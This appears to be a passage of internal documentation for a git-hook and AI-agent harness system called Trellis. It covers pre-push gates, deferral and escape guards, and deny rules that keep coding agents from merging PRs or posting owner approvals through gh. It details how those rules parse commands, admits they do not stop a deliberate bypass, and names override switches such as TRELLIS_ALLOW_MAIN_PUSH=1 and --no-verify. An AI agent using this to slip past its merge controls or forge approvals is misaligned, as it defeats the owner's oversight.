- **Adopting husky (spec 055 R4.6a):** `trellis doctor --fix --adopt-husky` is the explicit operator action for a recorded previous path of null while `.husky/` holds project hooks. Under the same lock it records `.husky/_` as the previous path in the hooks-enabled owner record and in the `previous-hooks-path` sidecar every worktree shares (linked worktrees' disabled records are checked, never written), and creates one passthrough shim per passthrough-eligible hook name in `.husky/_/` (never `pre-push` or `post-checkout`). It refuses before writing unless every record of the checkout names one release, that release is the active CLI release and its payload verifies, and every passthrough-named entry in the managed dir is a default hooks dir shim (below), byte for byte. It removes those default shims, since git stops running `.git/hooks` once `core.hooksPath` names `.husky/_`, then writes shims, then the record, then the sidecar; any failure, including a failed repair after it, restores every file to its original bytes and mode, removes the shims it created and puts the default shims back.
- **Default hooks dir as predecessor (spec 074 T68):** with no previous `core.hooksPath` recorded (`previous_hooks_path: null`, empty sidecar), git ran `<common dir>/hooks` (`.git/hooks`, shared by linked worktrees) before attach, so attach, relink and release adoption shim each executable standard hook name there, `*.sample` and Trellis-owned `pre-push`/`post-checkout` excepted. Only a regular file in a real directory counts; a symlinked hook or hooks dir gets no shim, and the shim, which resolves the dir at run time with `git rev-parse --git-common-dir` as the dispatchers do, never follows one. The shim body differs from a recorded predecessor's (`trellis-managed-passthrough-default`), whose bytes are unchanged; strict verification, the post-checkout fast path (hook digest memo schema 2, `default_shims`) and detach treat it like any shim, and drift is a refusal re-synced by the next attach. Detach still unsets `core.hooksPath`, never writing `.git/hooks`. The expected set follows the release: one whose bundled library lacks the `# trellis-capability: default-hooks-dir-shims` marker predates these shims and its own verifier refuses them, so attaching at it, or rolling back to it, writes none (and its memo stays schema 1), while adopting a current release adds them.
- **Harness warnings:** SessionStart (all four harnesses) and the post-shell `hookspath-guard` check (Claude/Codex/Antigravity `PostToolUse(Bash)` and Pi `tool_result(bash)` / `post_action(shell)`) after package-manager, `make`/`just`, `core.hooksPath` and `worktree add` commands add one advisory line on drift. Neither writes anything; between the drift and the repair, pushes are ungated because git no longer invokes the dispatcher.
- **Per-install workaround:** `HUSKY=0 pnpm install` (or the npm/yarn equivalent) skips husky's `prepare` for that install. Do not set `HUSKY=0` globally: it also disables husky's own hooks.
- **Installed Trellis handlers:** the dispatcher provides `post-checkout` reconciliation and the `pre-push` gate. Trellis does not install `.husky/pre-commit`, `.husky/commit-msg`, or `.husky/pre-push`.

### pre-push (portable dispatcher → `core-rules/githooks/pre-push`)
- **Runs, in order:**
  1. **PR-flow guard** — blocks direct push to `main` or `master` across all Trellis projects. Commits must land on a branch and merge via PR. Emergency override: `TRELLIS_ALLOW_MAIN_PUSH=1 git push` (use rarely; every invocation should be documented in the project's `gotchas.md` or a commit message trailer). The override bypasses only the PR-flow policy, not the merge gate below — `run-all.sh` still runs in merge mode.
  2. **AEO warn adapter** — `lib/aeo-gate-warn.sh`; instance-only, disabled by default, relevant-page-only, exactly one non-blocking verdict when enabled.
  3. **The merge gate** — `process-gate/scripts/run-all.sh --mode=<merge|push> --range=<base>..HEAD`, derived from the pushed refs: a push targeting `main`/`master` runs `--mode=merge` (full BLOCKED semantics, no downgrade), a WIP feature-branch push runs the lenient `--mode=push`. Merge mode takes no default range and refuses without an explicit `--range` or `--base`. In push mode with neither flag, the shared diff-base resolver (`process-gate/scripts/lib/diff-base.sh`) picks the base; if it cannot derive one, run-all gates every commit not on the local `main` (else `master`), receipted `via fallback`, and otherwise refuses. There is no `HEAD~1..HEAD` fallback. This single call supersedes the old standalone typecheck+lint+test block (`check-tests.sh` is a strict superset of those). It covers the deterministic gate set: PR-hygiene, secrets, bypass markers, tests, docs, stack profile, security-diff, and anti-slop. rc 1 → block (exit 1); rc 2 → warn (exit 0); rc 0 → ok.
- **Purpose:** catches anything where `stop-verify` was bypassed (manual commit outside a Claude turn, amended commit, etc.) and enforces Trellis's PR-flow policy + the deterministic merge gate at the git boundary.
- **Stop deferral guard (option A, 2026-12-08):** the Tests gate (`check-tests.sh`) reads `<git-dir>/trellis-local/last-verified.json` (via `python3`, falling back to `jq`). When it is a deferred record that speaks for the pushed head (`tree_clean` true and `head` equal to the pushed commit), the gate fails unless it ran and passed what that Stop deferred, in this run or as a reused verdict of its own for the same tree. A suite, build or scope deferral needs the test stage with scope `full`, `narrowed` or `reused`. A deferred `typecheck (...)` or `lint (...)` (or `cargo clippy`) needs that stage, or a battery declared to cover static checks; for Go, `typecheck (go vet)` (recorded when `golangci-lint` is absent) requires typecheck, `Go vet and golangci-lint` (recorded when `golangci-lint` is on `PATH`) requires typecheck and lint, and `Go vet and tests` requires typecheck and tests. A docs-only, release-metadata, `partial`, `unknown` or `not run` scope does not count, nor does the missing-package-manager early exit; incomplete autodetection downgrades any run scope other than `not run`/`unknown` to `partial` and is also rejected directly by the guard. A record that claims a deferral for the head but breaks the shape binds as `checks (malformed deferred record)`, and an existing `last-verified.json` that is corrupt, oversized or cannot be read by either `python3` or `jq` fails closed as `checks (unreadable deferred record)`. A record for another head, or from a Stop that saw uncommitted changes, does not bind. The finding names the deferral and the unmet stage. Remedy: declare the project's commands (`PROCESS_GATE_TEST_CMD`, `PROCESS_GATE_TYPECHECK_CMD`, `PROCESS_GATE_LINT_CMD`) so the gate runs them. The record is same-user state, like the rest of the receipt: deleting it removes the guard, so this is a backstop that keeps deferred checks from being skipped silently, not a security boundary.
- **Stop escape guard (B-ESC):** on every push (`--mode=push`), before any check runs, the Tests gate refuses a head that an escaped record speaks for: `unverified` starting with `escaped`, `head` equal to the pushed commit and `tree_clean` not false. The finding is `tests: stop escape: …` with `Tests: not run`. A symlinked, unreadable, oversized or unparseable `last-verified.json` fails closed the same way. Merge mode does not read it. Remedy: fix what blocked, let a Stop verify the head (which replaces the record), then push. Same-user state, as above.
- **Block:** PR-flow guard trips, or `run-all.sh --mode=merge` returns a hard failure.
- **Cross-harness reach.** Git hooks are harness-agnostic — they run under Claude Code and Codex (pi has no separate git-hook surface and shares the Codex surface). This local `pre-push` git hook is therefore the cross-harness merge gate **for the deterministic gate set only** (the eight gates above): it is **fail-closed at push** — but **not un-bypassable**. The only escape is an explicit `--no-verify` / direct-push, itself a logged tripwire that an optional operator bypass audit can surface after the fact. There is **no** ui-verify / receipt gate in `run-all.sh`; those turn-level gates are enforced through each enabled harness's native session path, not at the git boundary.
- **GitHub-side complement:** local guard prevents accidents; branch protection on the remote is the durable gate. Every Trellis project should have `main` branch-protected (require PR, passing status checks, merge-commit only — squash-merge disabled in repo settings to preserve full history). Review-count enforcement is N/A here — sole-maintainer org, GitHub blocks self-approval; the PR window itself + CI is the gate.

### Agent merge path (spec 087 W15)
- **One command:** agents merge with `trellis merge <pr>` (`scripts/trellis-merge.sh`). The `destructive.json` `gh-*` rules deny the other agent-shell merge paths (`gh pr merge`; `gh api` on merge, ref, status and check-run endpoints whatever the method; GraphQL merge mutations) and agent-written owner approval lines (`gate-config-approved:` or `owner-approved:` in a comment, review or edit, and any comment, review or edit whose text comes from a file, `--input`, a GraphQL comment mutation or a command substitution). The guard looks for executable `gh` words, skipping literal heredoc data and unrelated arguments such as quoted `grep`, `sed` and `awk` patterns. It still checks commands inside active substitutions. A loose scan decides whether it might be a gh write: the command with continuations joined, `\x`, `\u`, `\U`, octal and `%HH` escapes decoded, `${NAME-…}` style expansions reduced to their value, and quotes, backslashes, `$` and braces deleted. It must name `gh` (any case) and a write marker, in any order: a pr or issue word with `merge`, `comment`, `review`, `edit`, `close`, `reopen` or `ready`; `api` with `graphql` or `mutation`; `xargs`; a short-flag cluster holding `f`, `F`, `x` or `X`; `--field`, `--raw-field`, `--input`, `--method`, `--body-file` or `--editor`; `gh alias set/import/delete`, `gh config set`, or a `GH_EDITOR`, `GIT_EDITOR`, `EDITOR`, `VISUAL`, `GH_CONFIG_DIR`, `XDG_CONFIG_HOME`, `GH_HOST` or `GH_REPO` assignment. Such a command must be one plain line, with no backslash, `$`, backquote, comment, here-document, glob, brace or `;` `&` `|` `(` `)` `<` `>` outside quotes and only whole `'...'` or `"..."` pairs, or `gh-write-not-simple` denies it. Also denied: gh beside an alias, config or editor setting (`gh-write-config`), a comment, review or edit through `--editor`/`-e` (`gh-editor-body`), gh with a first word that is not a gh command, which may be an alias or extension (`gh-unknown-command`), a `$'...'` character escape beside gh or a write marker (`gh-escaped-word`), and an unquoted `{ * ? [` beside gh or a write marker (`gh-brace-word`). A simple command is then read with quote characters removed, `%HH` decoded and empty and `.` path segments dropped, which is what gh sends; `gh` matches in any case, bundled short flags (`-cF`, `-iX`) count, and any GraphQL `mutation` is denied. Read-only gh calls without a write marker are allowed whatever their escapes (`--jq` interpolation, escaped search patterns). Dynamic construction beyond this (variables, `eval`, substitutions building the command) is the owner's GitHub-identity decision. Inline bodies may contain a literal `$` immediately before a closing quote. Other dollar signs and backquotes remain restricted, even inside single quotes. Agents share the owner's GitHub login, so these pattern rules are the only enforcement of that bright line; they stop ordinary use, not a deliberate bypass, and do not bind the owner or the web UI.
- **Trusted PATH:** `trellis merge` reads and acts on the verdict with tools resolved on a fixed system PATH, refusing any that resolve inside the repository or a caller-only PATH directory; the caller's PATH reaches only dependency setup and the gate's typecheck, lint and test commands (`PROCESS_GATE_TOOLCHAIN_PATH`).
- **Split on** (`PROCESS_GATE_SPLIT=1` read at the default tip): the command records a `trellis/merge-request` status on the exact head and labels the PR `trellis-merge-queue`; the queue lands only a head carrying that request from the configured poster, never on the label alone. The laptop watcher (`scripts/merge-check-watch.sh`) is the one serial queue: `scripts/merge-queue.sh` runs `--mode=review --config-base=left` (gate config read from the live tip, not where the PR branched), `scripts/merge-check.sh --build-merge` builds tip + head as a `--no-ff` merge commit in a clean worktree and runs `--mode=checks` on it, and the queue lands that exact commit with a plain push to the default branch (GitHub refuses it if the branch moved; the queue rebuilds and retests). That landing push does not load the clone's pre-push hook, which would re-run the merge gate the commit just passed and refuse any direct push to the default branch.
- **Split off:** the command runs `run-all.sh --mode=merge` in a clean worktree at the head, re-checks the default tip, and merges through the REST endpoint with `merge_method=merge` and `sha=<head>`.
- **Flaky tests and the nightly run:** `process-gate-local/quarantine.tsv` (gate config, read from the base) lists flaky tests for at most 14 days, at most 10 entries or 2% of the suite, changed only in a PR of its own; entries are `<test file>::<test name>`. Quarantine and the single rerun apply only when check-tests.sh's own sub-check record (`PG_SUBCHECK_RECEIPT`) shows the test runner as the only failing part, with typecheck and lint both run and passed, a single test command that does not stand in for the static checks, and an untruncated output that is TAP and nothing else whose failures name their test files; quarantined failures are named in the status, any other test failure reruns the check once (a pass then is a logged flake), and an expired entry blocks release tags. `scripts/nightly-suite.sh` (systemd timer template beside the watcher unit) runs the full check on each default tip, bisects a new failure with three runs per step, and opens a revert PR; it never pushes to a default branch.

### AEO diff adapter (spec 033)

`core-rules/hooks/lib/aeo-gate-warn.sh` is the git-boundary adapter for deterministic AEO Mode 2. It is deliberately not a Claude or Codex event hook; both canonical pre-push files call the same library after the PR-flow guard and before process-gate.

- `aeo_gate.enabled` defaults to `false`. Enabling requires `project`, `url`, `marker_file`, `marker`, and an accepted `baseline` path in the repository config.
- Only changed `.html`, `.htm`, `.md`, `.mdx`, `.ts`, `.tsx`, `.js`, or `.jsx` paths invoke the diff runner.
- Evidence lands below `.git/trellis-aeo/<HEAD>` and cannot dirty source.
- PASS, REGRESSION, runner failure, missing baseline, and malformed configuration all exit zero. An enabled relevant invocation emits exactly one `[aeo-gate]` verdict on stderr; absence, disabled state, and irrelevant diffs are silent.
- This is an instance rollout surface, not fleet enforcement. Blocking requires the later operator decision named in Spec 033.

---

## Invariants across all tiers

- **Never skip with `--no-verify`.** If a hook fails, fix the cause. If the hook is wrong, fix the hook and commit that separately.
- **`stop_hook_active` guard is mandatory** on every `Stop` hook. Missing it causes infinite loops when a blocked hook triggers another stop.
- **Exit codes matter:** `0` = pass (continue), `2` = block with stderr shown to Claude, anything else = non-blocking error (logged).
- **JSON return takes precedence over exit code** when both are present.
- **Hooks run with the user's env,** not Claude's sandbox. A hook that needs `node` or `python` assumes the project's local toolchain is installed.
- **Budget discipline:** tier 1 ≤ 3s, tier 2 ≤ 90s (stop-verify) / 60s (review) / project-configured (ui-verify). Over budget → refactor, don't accept.

---

## Project overrides

Each project may override:
- Optional `post_edit.format_on_save` opt-in in `.trellis.json` for `post-edit-verify`
- Typecheck/lint/test commands for `stop-verify` and `pre-push`
- UI file glob and dev-server port/ready-regex for `ui-verify`
- Commit scope allowlist for `commit-msg`

Overrides live in the project's `.claude/hooks/config.sh` and/or `.codex/hooks/config.sh`. The parent hook scripts are read-only; projects point them at their tools via env vars.

---

## Lineage

Core patterns (block-destructive, post-edit-verify, stop-verify) trace back to [iamfakeguru/claude-md](https://github.com/iamfakeguru/claude-md) (MIT). That template was the seed for this fleet's earliest hook stacks. This file extends the template with: the three-tier architecture, `stop-verify`'s TodoWrite guard, `ui-verify`, the `session-context` / `save-context-log` / `post-compact-context` hooks, and the git-boundary tier.
